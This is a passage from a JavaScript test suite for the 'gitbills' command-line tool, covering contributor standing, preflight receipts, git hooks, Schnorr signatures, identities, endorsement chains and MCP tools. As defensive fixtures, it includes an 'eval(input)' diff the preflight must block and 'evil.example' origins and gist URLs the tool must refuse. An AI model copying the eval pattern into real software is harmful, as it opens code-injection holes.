  assert.match(s.out, /  Profile: https:\/\/gitbills\.com\/contributors\/octo-cat$/);
  // Three searches outside the login's own repositories, the token sent to GitHub only.
  const q = fetch.searches.map(x => x.q);
  assert.deepEqual(q.slice(0, 2), ['is:pr is:merged author:octo-cat -user:octo-cat', 'is:pr is:closed is:unmerged author:octo-cat -user:octo-cat']);
  assert.match(q[2], /^is:pr author:octo-cat -user:octo-cat created:>=\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\+00:00$/);
  assert.deepEqual(fetch.searches.map(x => [x.perPage, x.sort, x.auth]), [['50', 'created', 'Bearer t0k'], ['1', null, 'Bearer t0k'], ['1', null, 'Bearer t0k']]);
  assert.equal(fetch.passportAuth, undefined);
  const sj = JSON.parse((await run(['standing', 'octo-cat', '--json'], {fetch})).out);
  assert.deepEqual({...sj, passport: undefined}, {protocol: 'gitbills-standing/2', login: 'octo-cat', profile_url: 'https://gitbills.com/contributors/octo-cat',
    tier: 'proven_contributor', external_merged: 7, external_closed_unmerged: 3, external_merge_rate: 0.7, recent_7d_prs: 2, burst_warning: false,
    top_repos: [{repo: 'nodejs/node', merged: 2}, {repo: 'python/cpython', merged: 1}], incomplete_results: false, passport: undefined});
  assert.deepEqual(sj.passport.circuit_breaker, {server: 'clear', local: 'clear', adverse_rate: 0.2, adverse_pct: 20, threshold_pct: 22, min_judged: 3});
  assert.equal(sj.passport.merged_prs, 2);
  const smd = await run(['standing', 'octo-cat', '--markdown'], {fetch});
  assert.equal(smd.out, ['**GitBills standing:** `octo-cat` is `proven_contributor`: 7 pull request(s) merged and 3 closed unmerged outside their own '
    + 'repositories (merge rate 0.7), 2 opened in 7 days.',
  'Merged into `nodejs/node` (2), `python/cpython` (1). From public GitHub data: [Contributor Passport](https://gitbills.com/contributors/octo-cat)'].join('\n'));
  assert.equal((await run(['standing', 'octo-cat', '--json', '--markdown'], {fetch})).code, 2);
  // A burst: 15 or more opened in 7 days with a merge rate under 0.25 (or none resolved).
  const burst = await run(['standing', 'octo-cat', '--markdown'], {fetch: standingFetch(null, {}, {merged: 1, closed: 9, recent: 30})});
  assert.match(burst.out, /^\*\*GitBills standing:\*\* `octo-cat` is `high_volume_low_merge` \(\*\*burst warning\*\*\): 1 pull request\(s\) merged and 9 closed/);
  const none = await run(['standing', 'octo-cat'], {fetch: standingFetch(null, {}, {merged: 0, closed: 0, recent: 0})});
  assert.match(none.out, /^GitBills standing: @octo-cat: newcomer\n  GitHub: 0 pull request\(s\) merged and 0 closed unmerged outside their own repositories \(no merge rate yet\)/);
  assert.match(none.out, /gitbills\.com passport: not available yet/);
  // The server's breaker wins; when the counts disagree, both are shown.
  const tripped = {...passport, circuit_breaker: {...passport.circuit_breaker, tripped: true}};
  const both = await run(['standing', 'octo-cat'], {fetch: standingFetch(tripped)});
  assert.match(both.out, /Circuit breaker: tripped; the counts here say clear/);
  const fresh = await run(['standing', 'octo-cat'], {fetch: standingFetch({protocol: 'gitbills-standing/1', login: 'octo-cat', known: false,
    vouch_line_capacity: 0, available_avals: 0, circuit_breaker: {tripped: false}, stats: {merged_prs: 0, scouted_merged_prs: 0, scouted_rejected_prs: 0},
    merge_receipts: [], scout_avals: []})});
  assert.match(fresh.out, /gitbills\.com passport \(no record yet: every count starts at 0\):/);
  assert.match(fresh.out, /; vouch line 0$/m);
  assert.equal((await run(['standing', 'bad_login'])).code, 2);
  // An answer of another kind (the server's repository-page descriptor) is no passport, never blanks; GitHub's failures fail.
  const page = async () => jsonResponse(200, {protocol: 'gitbills-triage/1', canonical_url: 'https://gitbills.com/contributors/x'});
  const na = await run(['standing', 'octo-cat'], {fetch: standingFetch({protocol: 'gitbills-triage/1', canonical_url: 'x'})});
  assert.equal(na.code, 0, na.err);
  assert.match(na.out, /gitbills\.com passport: not available yet/);
  const odd = await run(['standing', 'octo-cat'], {fetch: page});
  assert.equal(odd.code, 1);
  assert.match(odd.err, /GitHub search answered without a total_count/);
  const missing = await run(['standing', 'ghost'], {fetch: async () => jsonResponse(422, {message: 'Validation Failed'})});
  assert.equal(missing.code, 1);
  assert.match(missing.err, /@ghost was not found on GitHub/);
  const limited = await run(['standing', 'octo-cat'], {fetch: async () => jsonResponse(403, {message: 'API rate limit exceeded'})});
  assert.match(limited.err, /rate limited/);
  assert.equal((await run(['receipt', 'octo/repo#1'], {fetch: page})).code, 1);
  assert.equal((await run(['triage', 'octo/repo'], {fetch: page})).code, 1);
  // The GET fallback answers with the repository page's descriptor: buckets as labels, no rows. That is no scan (no "0 open").
  const descriptor = async (url, opts) => (opts?.method === 'POST' ? jsonResponse(404, {}) : jsonResponse(200, {protocol: 'gitbills-triage/1',
    buckets: [{id: 'ready_for_review', label: 'Ready'}], limits: {max: 20}}));
  const d = await run(['triage', 'octo/repo'], {fetch: descriptor});
  assert.equal(d.code, 1);
  assert.match(d.err, /has no triage of octo\/repo yet/);
  assert.ok(!d.out.includes('0 open pull request'));
});

test('preflight --markdown --author adds two standing lines after the receipt; the check itself sends nothing', async () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, 'clean.diff'), fileDiff('README.md', ['Hello.']));
  fs.writeFileSync(path.join(dir, 'bad.diff'), fileDiff('src/x.js', ['const v = eval(input);']));
  const args = ['preflight', '--diff', 'clean.diff', '--markdown', '--no-policy', '--repo', 'octo/repo', '--pr', '5'];
  const plain = await run(args, {cwd: dir});
  const md = await run([...args, '--author', '@octo-cat'], {cwd: dir, fetch: standingFetch(null)});
  assert.equal(md.code, 0, md.err);
  const lines = md.out.split('\n');
  assert.equal(lines.length, 4);
  assert.equal(lines.slice(0, 2).join('\n'), plain.out, 'the receipt is the same');
  assert.match(lines[2], /^\*\*GitBills standing:\*\* `octo-cat` is `proven_contributor`: 7 pull request\(s\) merged/);
  assert.match(lines[3], /\[Contributor Passport\]\(https:\/\/gitbills\.com\/contributors\/octo-cat\)$/);
  const blocked = await run(['preflight', '--diff', 'bad.diff', '--markdown', '--no-policy', '--author', 'octo-cat'], {cwd: dir, fetch: standingFetch(null)});
  assert.equal(blocked.code, 1, 'the exit code is the preflight\'s');
  assert.equal(blocked.out.split('\n').length, 4);
  // A lookup that fails leaves the receipt as it is, with a note; --author goes with --markdown only.
  const down = await run([...args, '--author', 'octo-cat'], {cwd: dir});
  assert.equal(down.code, 0);
  assert.equal(down.out, plain.out);
  assert.match(down.err, /note: no standing for @octo-cat: Could not reach api\.github\.com/);
  assert.equal((await run(['preflight', '--diff', 'clean.diff', '--author', 'octo-cat'], {cwd: dir})).code, 2);
  assert.equal((await run(['preflight', '--diff', 'clean.diff', '--json', '--author', 'octo-cat'], {cwd: dir})).code, 2);
  assert.equal((await run([...args, '--author', 'bad_login'], {cwd: dir})).code, 2);
});

test('GITBILLS_ORIGIN redirects the online commands only to a clean origin', async () => {
  const seen = [];
  const fetch = async url => { seen.push(String(url)); return jsonResponse(404, {}); };
  await run(['receipt', 'octo/repo#1'], {fetch, env: {GITBILLS_ORIGIN: 'http://127.0.0.1:9999'}});
  await run(['receipt', 'octo/repo#1'], {fetch, env: {GITBILLS_ORIGIN: 'http://evil.example'}});
  assert.deepEqual(seen, ['http://127.0.0.1:9999/octo/repo/pull/1?format=json', 'https://gitbills.com/octo/repo/pull/1?format=json']);
});

test('gitbills hook: install, status, uninstall, unmanaged guard, --force, and symlink refusal', {skip: !hasGit && 'git is not installed'}, async () => {
  const {dir} = gitRepo();
  const hookFile = path.join(dir, '.git', 'hooks', 'pre-push');
  fs.rmSync(hookFile, {force: true});
  const s0 = await run(['hook', 'status', '--json'], {cwd: dir});
  assert.equal(s0.code, 0, s0.err);
  assert.deepEqual(JSON.parse(s0.out), {protocol: 'gitbills-hook/1', hook: 'pre-push', path: hookFile, status: 'not_installed'});
  assert.equal((await run(['hook', '--json'], {cwd: dir})).out, s0.out);
  const u0 = await run(['hook', 'uninstall', '--json'], {cwd: dir});
  assert.equal(u0.code, 0);
  assert.equal(JSON.parse(u0.out).status, 'not_installed');

  const ins = await run(['hook', 'install', '--json'], {cwd: dir});
  assert.equal(ins.code, 0, ins.err);
  assert.deepEqual(JSON.parse(ins.out), {protocol: 'gitbills-hook/1', hook: 'pre-push', path: hookFile, status: 'installed'});
  const body = fs.readFileSync(hookFile, 'utf8');
  assert.equal(body, renderHookScript('pre-push'));
  assert.ok(body.includes(HOOK_MARKER));
  assert.ok(body.includes(`${UVX_COMMAND} preflight`));
  assert.ok(body.includes(`${NPX_COMMAND} preflight`));
  assert.ok(body.includes('git push --no-verify'));
  if (process.platform !== 'win32') assert.equal(fs.statSync(hookFile).mode & 0o777, 0o755);

  const s1 = await run(['hook', 'status', '--json'], {cwd: dir});
  assert.equal(JSON.parse(s1.out).status, 'installed');
  const rem = await run(['hook', 'uninstall', '--json'], {cwd: dir});
  assert.equal(rem.code, 0);
  assert.equal(JSON.parse(rem.out).status, 'removed');
  assert.ok(!fs.existsSync(hookFile));

  // Unmanaged hook: install without --force and uninstall both exit 1 without touching the file.
  fs.writeFileSync(hookFile, '#!/bin/sh\necho custom\n');
  assert.equal(JSON.parse((await run(['hook', 'status', '--json'], {cwd: dir})).out).status, 'unmanaged_hook');
  const blockedInstall = await run(['hook', 'install', '--json'], {cwd: dir});
  assert.equal(blockedInstall.code, 1);
  assert.equal(JSON.parse(blockedInstall.out).status, 'unmanaged_hook');
  const blockedUninstall = await run(['hook', 'uninstall'], {cwd: dir});
  assert.equal(blockedUninstall.code, 1);
  assert.match(blockedUninstall.err, /unmanaged pre-push hook/);
  assert.equal(fs.readFileSync(hookFile, 'utf8'), '#!/bin/sh\necho custom\n');

  const forced = await run(['hook', 'install', '--force', '--json'], {cwd: dir});
  assert.equal(forced.code, 0);
  assert.equal(JSON.parse(forced.out).status, 'installed');
  assert.ok(fs.readFileSync(hookFile, 'utf8').includes(HOOK_MARKER));

  // pre-commit hook option
  const pc = await run(['hook', 'install', '--hook', 'pre-commit', '--json'], {cwd: dir});
  assert.equal(pc.code, 0);
  assert.equal(JSON.parse(pc.out).hook, 'pre-commit');
  assert.ok(fs.existsSync(path.join(dir, '.git', 'hooks', 'pre-commit')));

  // Invalid flags and non-repo exit 2
  for (const bad of [['bogus'], ['status', '--force'], ['uninstall', '--force'], ['install', '--hook', 'post-merge'], ['status', 'extra']]) {
    assert.equal((await run(['hook', ...bad], {cwd: dir})).code, 2, bad.join(' '));
  }
  assert.equal((await run(['hook', 'status'], {cwd: tmp()})).code, 2);

  // Symlinked or junction .git/hooks refused via lstat (exit 2)
  if (process.platform === 'win32' || canSymlink) {
    const {dir: dir2} = gitRepo();
    const hooksDir = path.join(dir2, '.git', 'hooks');
    const outside = tmp();
    fs.rmSync(hooksDir, {recursive: true, force: true});
    fs.symlinkSync(outside, hooksDir, process.platform === 'win32' ? 'junction' : 'dir');
    const sym = await run(['hook', 'install'], {cwd: dir2});
    assert.equal(sym.code, 2);
    assert.match(sym.err, /symbolic link or junction/);
  }
});

function pythonCmd() {
  for (const c of [process.env.GITBILLS_TEST_PYTHON, 'python3', 'python'].filter(Boolean)) {
    try {
      const v = execFileSync(c, ['-c', 'import sys; print(sys.version_info >= (3, 10))'], {encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore']});
      if (v.trim() === 'True') return c;
    } catch { /* try the next */ }
  }
  return null;
}

test('secp256k1 Basis Schnorr and BLAKE2b-256 vectors match Python byte for byte', () => {
  assert.equal(bytesToHex(blake2b256(Buffer.from('abc', 'utf8'))),
    'bddd813c634239723171ef3fee98579b94964e3bb1cb3e427262c8c068d52319');
  const sk1 = '0000000000000000000000000000000000000000000000000000000000000001';
  assert.equal(derivePublicKey(sk1), '0279be667ef9dcbbac55a06295ce870b07029bfcdb2dce28d959f2815b16f81798');
  const sk = '0000000000000000000000000000000000000000000000000000000000000042';
  const pk = derivePublicKey(sk);
  const msg = 'valun-endorse/1\nvalun-testnet-1\nvend_0102030405060708';
  const detSig = schnorrSign(msg, sk, {deterministic: true});
  assert.equal(detSig.length, 130);
  assert.equal(schnorrVerify(detSig, msg, pk), true);
  assert.equal(schnorrVerify(detSig, `${msg}!`, pk), false);
  assert.equal(schnorrVerify(detSig, msg, derivePublicKey(sk1)), false);
  const rndSig = schnorrSign(msg, sk);
  assert.equal(schnorrVerify(rndSig, msg, pk), true);
  // High-bit z (>= 2^255) is refused
  const highZ = detSig.slice(0, 66) + '8' + detSig.slice(67);
  assert.equal(schnorrVerify(highZ, msg, pk), false);
  const py = pythonCmd();
  if (py) {
    const code = [
      'import json, sys',
      'sys.path.insert(0, sys.argv[1])',
      'from gitbills.schnorr import blake2b256, derive_public_key, schnorr_sign, schnorr_verify',
      'sk, msg, js_det, js_rnd = sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5]',
      'pk = derive_public_key(sk)',
      'py_det = schnorr_sign(msg, sk, deterministic=True)',
      'py_rnd = schnorr_sign(msg, sk, deterministic=False)',
      'print(json.dumps({"b2": blake2b256(b"abc").hex(), "pk": pk, "det": py_det, "rnd": py_rnd, "v_det": schnorr_verify(js_det, msg, pk), "v_rnd": schnorr_verify(js_rnd, msg, pk)}))',
    ].join('\n');
    const pyOut = JSON.parse(execFileSync(py, ['-B', '-c', code, path.join(ROOT, 'python'), sk, msg, detSig, rndSig], {encoding: 'utf8'}));
    assert.equal(pyOut.b2, 'bddd813c634239723171ef3fee98579b94964e3bb1cb3e427262c8c068d52319');
    assert.equal(pyOut.pk, pk);
    assert.equal(pyOut.det, detSig);
    assert.equal(pyOut.v_det, true);
    assert.equal(pyOut.v_rnd, true);
    assert.equal(schnorrVerify(pyOut.rnd, msg, pk), true);
  }
});

test('gitbills id: init, show, sign, verify, symlink refusal, and --register against local HTTP server', async () => {
  const dir = tmp();
  const home = path.join(dir, 'gbhome');
  // Missing identity exits 1
  const missing = await run(['id'], {cwd: dir, env: {GITBILLS_HOME: home}});
  assert.equal(missing.code, 1);
  assert.match(missing.err, /gitbills id init --handle/);

  // Init local identity
  const initRes = await run(['id', 'init', '--handle', 'alice-agent', '--json'], {cwd: dir, env: {GITBILLS_HOME: home}});
  assert.equal(initRes.code, 0, initRes.err);
  assert.ok(!initRes.out.includes('secret_key') && !initRes.err.includes('secret_key'));
  const view = JSON.parse(initRes.out);
  assert.equal(view.protocol, 'gitbills-id/1');
  assert.equal(view.handle, 'alice-agent');
  assert.match(view.pubkey, /^0[23][0-9a-f]{64}$/);
  assert.equal(view.fingerprint.length, 16);
  assert.equal(view.registered, false);
  assert.equal(view.secret_key, undefined);
  const rawDisk = JSON.parse(fs.readFileSync(path.join(home, 'identity.json'), 'utf8'));
  assert.match(rawDisk.secret_key, /^[0-9a-f]{64}$/);
  assert.ok(!initRes.out.includes(rawDisk.secret_key));

  // Refuses overwrite without --force
  const dup = await run(['id', 'init', '--handle', 'alice-agent'], {cwd: dir, env: {GITBILLS_HOME: home}});
  assert.equal(dup.code, 1);
  assert.match(dup.err, /--force/);

  // Show (default and subcommand, terminal and JSON)
  const showTerm = await run(['id'], {cwd: dir, env: {GITBILLS_HOME: home}});
  assert.equal(showTerm.code, 0);
  assert.equal(showTerm.out.split('\n').length, 4);
  assert.ok(!showTerm.out.includes(rawDisk.secret_key));
  const showJson = JSON.parse((await run(['id', 'show', '--json'], {cwd: dir, env: {GITBILLS_HOME: home}})).out);
  assert.equal(showJson.pubkey, view.pubkey);
  assert.equal(showJson.secret_key, undefined);

  // Sign and verify
  const signRes = await run(['id', 'sign', 'ship clean code', '--json'], {cwd: dir, env: {GITBILLS_HOME: home}});
  assert.equal(signRes.code, 0, signRes.err);
  const sigObj = JSON.parse(signRes.out);
  assert.equal(sigObj.protocol, 'gitbills-sig/1');
  assert.equal(sigObj.pubkey, view.pubkey);
  assert.ok(!signRes.out.includes(rawDisk.secret_key));

  const verOk = await run(['id', 'verify', sigObj.pubkey, 'ship clean code', sigObj.signature, '--json'], {cwd: dir});
  assert.equal(verOk.code, 0);
  assert.equal(JSON.parse(verOk.out).valid, true);

  const verBad = await run(['id', 'verify', sigObj.pubkey, 'tampered message', sigObj.signature, '--json'], {cwd: dir});
  assert.equal(verBad.code, 1);
  assert.equal(JSON.parse(verBad.out).valid, false);

  // Symlink or junction refusal
  if (process.platform === 'win32' || canSymlink) {
    const linkHome = path.join(dir, 'linked-home');
    fs.symlinkSync(home, linkHome, process.platform === 'win32' ? 'junction' : 'dir');
    const sym = await run(['id', 'show'], {cwd: dir, env: {GITBILLS_HOME: linkHome}});
    assert.equal(sym.code, 2);
    assert.match(sym.err, /symbolic link or junction/);
  }

  // --register against a real local HTTP server
  const seenRequests = [];
  const server = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', c => chunks.push(c));
    req.on('end', () => {
      const body = chunks.length ? JSON.parse(Buffer.concat(chunks).toString('utf8')) : null;
      seenRequests.push({method: req.method, url: req.url, body});
      const json = (status, payload) => {
        res.writeHead(status, {'content-type': 'application/json'});
        res.end(JSON.stringify(payload));
      };
      if (req.method === 'POST' && req.url === '/pilot/v1/join-sandbox') {
        return json(200, {participant_id: 'vp_a1b2c3d4e5f6', network: 'valun-testnet-1', enrollment_code: 'enroll-code-xyz'});
      }
      if (req.method === 'POST' && req.url === '/pilot/v1/enroll') {
        assert.equal(body.participant_id, 'vp_a1b2c3d4e5f6');
        assert.equal(body.code, 'enroll-code-xyz');
        const expectedStmt = ['valun-pilot/enroll/1', 'valun-testnet-1', 'vp_a1b2c3d4e5f6', body.pubkey,
          sha256Hex('enroll-code-xyz')].join('\n');
        assert.ok(schnorrVerify(body.signature, expectedStmt, body.pubkey));
        return json(200, {ok: true, participant_id: body.participant_id, agent_token: 'tok_never_echoed'});
      }
      return json(404, {error: 'not_found'});
    });
  });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  try {
    const origin = `http://127.0.0.1:${server.address().port}`;
    const regHome = path.join(dir, 'reghome');
    assert.equal((await run(['id', 'init', '--register'], {cwd: dir, env: {GITBILLS_HOME: regHome, GITBILLS_ORIGIN: origin}, fetch: globalThis.fetch})).code, 2);
    const reg = await run(['id', 'init', '--handle', 'reg-agent', '--register', '--json'],
      {cwd: dir, env: {GITBILLS_HOME: regHome, GITBILLS_ORIGIN: origin}, fetch: globalThis.fetch});
    assert.equal(reg.code, 0, reg.err);
    assert.ok(!reg.out.includes('tok_never_echoed') && !reg.out.includes('secret_key'));
    const regView = JSON.parse(reg.out);
    assert.equal(regView.registered, true);
    assert.equal(regView.participant_id, 'vp_a1b2c3d4e5f6');
    assert.equal(regView.network, 'valun-testnet-1');
    assert.equal(regView.registered_origin, origin);
    assert.equal(seenRequests.length, 2);
    assert.deepEqual(seenRequests[0].body, {handle: 'reg-agent', about: 'GitBills autonomous contributor'});
  } finally {
    server.closeAllConnections?.();
    server.close();
  }
});

test('gitbills endorse: 3-hop circular loop (alice -> bob -> carol -> alice), tamper rejection, verify, and --post', async () => {
  const dir = tmp();
  // Missing identity exits 1 cleanly
  const noId = await run(['endorse', '--to', 'bob', '--origin', 'octo/repo#1', '--target', 'octo/repo#2'],
    {cwd: dir, env: {GITBILLS_HOME: path.join(dir, 'missing')}});
  assert.equal(noId.code, 1);
  assert.match(noId.err, /gitbills id init --handle/);

  const idAlice = path.join(dir, 'alice.json');
  const idBob = path.join(dir, 'bob.json');
  const idCarol = path.join(dir, 'carol.json');
  for (const [h, f] of [['alice', idAlice], ['bob', idBob], ['carol', idCarol]]) {
    assert.equal((await run(['id', 'init', '--handle', h, '--identity', f], {cwd: dir})).code, 0);
  }

  // Hop 1: alice -> bob
  const h1Res = await run(['endorse', '--identity', idAlice, '--to', 'bob', '--origin', 'octo/repo#10',
    '--target', 'octo/repo#11', '--amount', '100000', '--purpose', 'pay_peer', '--json'], {cwd: dir});
  assert.equal(h1Res.code, 0, h1Res.err);
  const e1 = JSON.parse(h1Res.out);
  assert.equal(e1.protocol, 'valun-endorse/1');
  assert.equal(e1.posted, false);
  const chainId = e1.hop.chain_id;

  // Hop 2: bob -> carol
  const h2Res = await run(['endorse', '--identity', idBob, '--to', 'carol', '--origin', 'octo/repo#10',
    '--target', 'octo/repo#12', '--chain', chainId, '--hop', '2', '--prev-sha256', e1.hop_sha256,
    '--amount', '100000', '--purpose', 'vouch_pr', '--json'], {cwd: dir});
  assert.equal(h2Res.code, 0, h2Res.err);
  const e2 = JSON.parse(h2Res.out);

  // Hop 3: carol -> alice (closes the circular par set-off loop!)
  const h3Res = await run(['endorse', '--identity', idCarol, '--to', 'alice', '--origin', 'octo/repo#10',
    '--target', 'octo/repo#13', '--chain', chainId, '--hop', '3', '--prev-sha256', e2.hop_sha256,
    '--amount', '100000', '--purpose', 'relay_bounty', '--json'], {cwd: dir});
  assert.equal(h3Res.code, 0, h3Res.err);
  const e3 = JSON.parse(h3Res.out);

  const chainFile = path.join(dir, 'loop.json');
  fs.writeFileSync(chainFile, JSON.stringify({hops: [e1.hop, e2.hop, e3.hop]}));
  const vOk = await run(['endorse', 'verify', chainFile, '--json'], {cwd: dir});
  assert.equal(vOk.code, 0, vOk.err);
  const vr = JSON.parse(vOk.out);
  assert.equal(vr.ok, true);
  assert.equal(vr.hop_count, 3);
  assert.deepEqual(vr.parties, ['alice', 'bob', 'carol', 'alice']);
  assert.equal(vr.loop_closed, true);
  assert.equal(vr.velocity_multiplier, 3);
  assert.equal(vr.velocity_bps, 30000);
  assert.equal(vr.chain_sha256, e3.hop_sha256);

  // Stdin single {hop} verification
  const vStdin = await run(['endorse', 'verify', '-'], {cwd: dir, stdin: h1Res.out});
  assert.equal(vStdin.code, 0, vStdin.err);
  assert.match(vStdin.out, /GitBills bill verification: valid/);

  // Tamper rejection: mutated amount and broken prev_hop_sha256
  const tampered = {...e2.hop, amount_micro_credits: 50000};
  const vTamper = await run(['endorse', 'verify', '-', '--json'], {cwd: dir, stdin: JSON.stringify([e1.hop, tampered, e3.hop])});
  assert.equal(vTamper.code, 1);
  assert.equal(JSON.parse(vTamper.out).ok, false);
  assert.equal(JSON.parse(vTamper.out).reason, 'invalid_signature_or_expired');

  const brokenLink = {...e2.hop, prev_hop_sha256: 'a'.repeat(64)};
  const vBroken = await run(['endorse', 'verify', '-', '--json'], {cwd: dir, stdin: JSON.stringify([e1.hop, brokenLink])});
  assert.equal(vBroken.code, 1);
  assert.equal(JSON.parse(vBroken.out).reason, 'broken_prev_hash');

  // --post against mock HTTP server
  const postedBodies = [];
  const server = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', c => chunks.push(c));
    req.on('end', () => {
      postedBodies.push({method: req.method, url: req.url, body: JSON.parse(Buffer.concat(chunks).toString('utf8'))});
      res.writeHead(200, {'content-type': 'application/json'});
      res.end(JSON.stringify({ok: true, recorded: true, chain_id: chainId}));
    });
  });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  try {
    const origin = `http://127.0.0.1:${server.address().port}`;
    const postRes = await run(['endorse', '--identity', idAlice, '--to', 'bob', '--origin', 'octo/repo#20',
      '--target', 'octo/repo#21', '--post', '--json'],
    {cwd: dir, env: {GITBILLS_ORIGIN: origin}, fetch: globalThis.fetch});
    assert.equal(postRes.code, 0, postRes.err);
    const pj = JSON.parse(postRes.out);
    assert.equal(pj.posted, true);
    assert.equal(pj.server_receipt.recorded, true);
    assert.equal(postedBodies.length, 1);
    assert.equal(postedBodies[0].url, '/pilot/v1/endorse');
    assert.equal(verifyEndorsementChain([postedBodies[0].body]).ok, true);
  } finally {
    server.closeAllConnections?.();
    server.close();
  }
});

test('gitbills credit and MCP gitbills_verify_bill + gitbills_credit', async () => {
  const creditPayload = {
    protocol: 'gitbills-credit/1',
    circulation: {
      chain_count: 2, independent_chains: 2, hop_count: 5, closed_loops: 1,
      total_face_micro_credits: 200000, total_endorsed_micro_credits: 500000,
      chains: [{chain_id: 'vend_1122334455667788', origin_ref: 'fitzss/gitbills#1', hop_count: 3,
        parties: ['alice', 'bob', 'carol', 'alice'], current_holder: 'alice', face_micro_credits: 100000,
        total_endorsed_micro_credits: 300000, velocity_multiplier: 3, loop_closed: true}],
    },
    acceptance_houses: {
      summary: {underwriter_count: 2, total_vouches: 10, total_merged: 9, total_resolved: 10,
        total_verified_slop_defaults: 1, suspended_underwriters: 0},
      independent: {underwriters: [{underwriter_handle: 'alice-house', vouch_count: 6, merge_rate_pct: 100,
        realized_default_bps: 0, circuit_breaker_status: 'veteran', vouch_capacity_multiplier: 1.5,
        par_pricing: {implied_pct_of_face: 100, par_status: 'at_par'}}]},
    },
    pow_reserves: {
      status: 'active', active_locks: 2, verified_height: 845000, total_locked_atomic: 500000,
      networks: ['bitcoin', 'ergo-testnet'],
    },
  };
  const scorecardAlice = {
    protocol: 'valun-underwriter-scorecard/1', filter_handle: 'alice-house',
    summary: {underwriter_count: 1, total_vouches: 6, total_merged: 6, total_resolved: 6,
      total_verified_slop_defaults: 0, suspended_underwriters: 0},
    independent: {underwriters: creditPayload.acceptance_houses.independent.underwriters},
  };
  const seen = [];
  const server = http.createServer((req, res) => {
    seen.push(req.url);
    const json = (status, body) => { res.writeHead(status, {'content-type': 'application/json'}); res.end(JSON.stringify(body)); };
    if (req.url === '/credit?format=json') return json(200, creditPayload);
    if (req.url === '/pilot/v1/endorse/scorecard?handle=alice-house') return json(200, scorecardAlice);
    if (req.url === '/pilot/v1/endorse') return json(200, {chains: creditPayload.circulation.chains});
    return json(404, {});
  });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  try {
    const origin = `http://127.0.0.1:${server.address().port}`;
    const env = {GITBILLS_ORIGIN: origin};
    const term = await run(['credit'], {env, fetch: globalThis.fetch});
    assert.equal(term.code, 0, term.err);
    assert.match(term.out, /Circulating bills: 2 chain\(s\), 5 hop\(s\), 1 closed par set-off loop\(s\)/);
    assert.match(term.out, /22% circuit breaker/);
    assert.match(term.out, /PoW reserves: active, 2 active lock\(s\), networks: bitcoin, ergo-testnet/);

    const cj = JSON.parse((await run(['credit', '@alice-house', '--json'], {env, fetch: globalThis.fetch})).out);
    assert.equal(cj.protocol, 'gitbills-credit/1');
    assert.equal(cj.handle, 'alice-house');
    assert.equal(cj.acceptance_houses.underwriters[0].handle, 'alice-house');
    assert.match(cj.badge_markdown, /badge\/underwriter\/alice-house\.svg/);

    // MCP gitbills_credit and gitbills_verify_bill
    const skA = '0000000000000000000000000000000000000000000000000000000000000011';
    const skB = '0000000000000000000000000000000000000000000000000000000000000022';
    const skC = '0000000000000000000000000000000000000000000000000000000000000033';
    const hop1 = signEndorsementHop({chain_id: 'vend_1122334455667788', hop_index: 1, origin_ref: 'a/b#1',
      endorser_handle: 'alice', endorsee_handle: 'bob', target_ref: 'a/b#2'}, skA);
    const hop2 = signEndorsementHop({chain_id: 'vend_1122334455667788', hop_index: 2, prev_hop_sha256: endorseHopDigest(hop1),
      origin_ref: 'a/b#1', endorser_handle: 'bob', endorsee_handle: 'carol', target_ref: 'a/b#3'}, skB);
    const hop3 = signEndorsementHop({chain_id: 'vend_1122334455667788', hop_index: 3, prev_hop_sha256: endorseHopDigest(hop2),
      origin_ref: 'a/b#1', endorser_handle: 'carol', endorsee_handle: 'alice', target_ref: 'a/b#4'}, skC);

    const mcpVerify = await handleMcpMessage(
      {jsonrpc: '2.0', id: 1, method: 'tools/call', params: {name: 'gitbills_verify_bill', arguments: {hops: [hop1, hop2, hop3]}}},
      {env},
    );
    assert.equal(mcpVerify.result.isError, false);
    assert.equal(mcpVerify.result.structuredContent.ok, true);
    assert.equal(mcpVerify.result.structuredContent.loop_closed, true);
    assert.equal(mcpVerify.result.structuredContent.velocity_multiplier, 3);

    const mcpCredit = await handleMcpMessage(
      {jsonrpc: '2.0', id: 2, method: 'tools/call', params: {name: 'gitbills_credit', arguments: {handle: 'alice-house'}}},
      {env, fetchImpl: globalThis.fetch},
    );
    assert.equal(mcpCredit.result.isError, false);
    assert.equal(mcpCredit.result.structuredContent.handle, 'alice-house');
  } finally {
    server.closeAllConnections?.();
    server.close();
  }
});

test('gitbills id bind-github and verify-github: offline, --gist, --create-gist, --post, tamper rejection, and Python parity', async () => {
  const dir = tmp();
  const home = path.join(dir, 'gbhome');
  const gistId = '0123456789abcdef0123456789abcdef';
  const gistUrl = `https://gist.github.com/octo-cat/${gistId}`;

  // Missing identity exits 1; missing --login or --post without gist exits 2
  assert.equal((await run(['id', 'bind-github', '--login', 'Octo-Cat'], {cwd: dir, env: {GITBILLS_HOME: home}})).code, 1);
  assert.equal((await run(['id', 'init', '--handle', 'alice-agent'], {cwd: dir, env: {GITBILLS_HOME: home}})).code, 0);
  const beforeDisk = JSON.parse(fs.readFileSync(path.join(home, 'identity.json'), 'utf8'));

  assert.equal((await run(['id', 'bind-github'], {cwd: dir, env: {GITBILLS_HOME: home}})).code, 2);
  const postNoGist = await run(['id', 'bind-github', '--login', 'Octo-Cat', '--post'], {cwd: dir, env: {GITBILLS_HOME: home}});
  assert.equal(postNoGist.code, 2);
  assert.match(postNoGist.err, /--post requires --gist.*or --create-gist/);
  assert.equal((await run(['id', 'bind-github', '--login', 'Octo-Cat', '--gist', gistId, '--create-gist'],
    {cwd: dir, env: {GITBILLS_HOME: home}})).code, 2);
  for (const badLogin of ['-bad', 'bad-', 'bad--login', 'bad_login', 'a'.repeat(40)]) {
    assert.equal((await run(['id', 'bind-github', '--login', badLogin], {cwd: dir, env: {GITBILLS_HOME: home}})).code, 2, badLogin);
  }
  for (const badGist of ['short1234', 'g'.repeat(32), 'https://evil.example/octo/0123456789abcdef0123456789abcdef']) {
    assert.equal((await run(['id', 'bind-github', '--login', 'Octo-Cat', '--gist', badGist],
      {cwd: dir, env: {GITBILLS_HOME: home}})).code, 2, badGist);
  }

  // 1. 100% offline bind-github (JSON + terminal instructions)
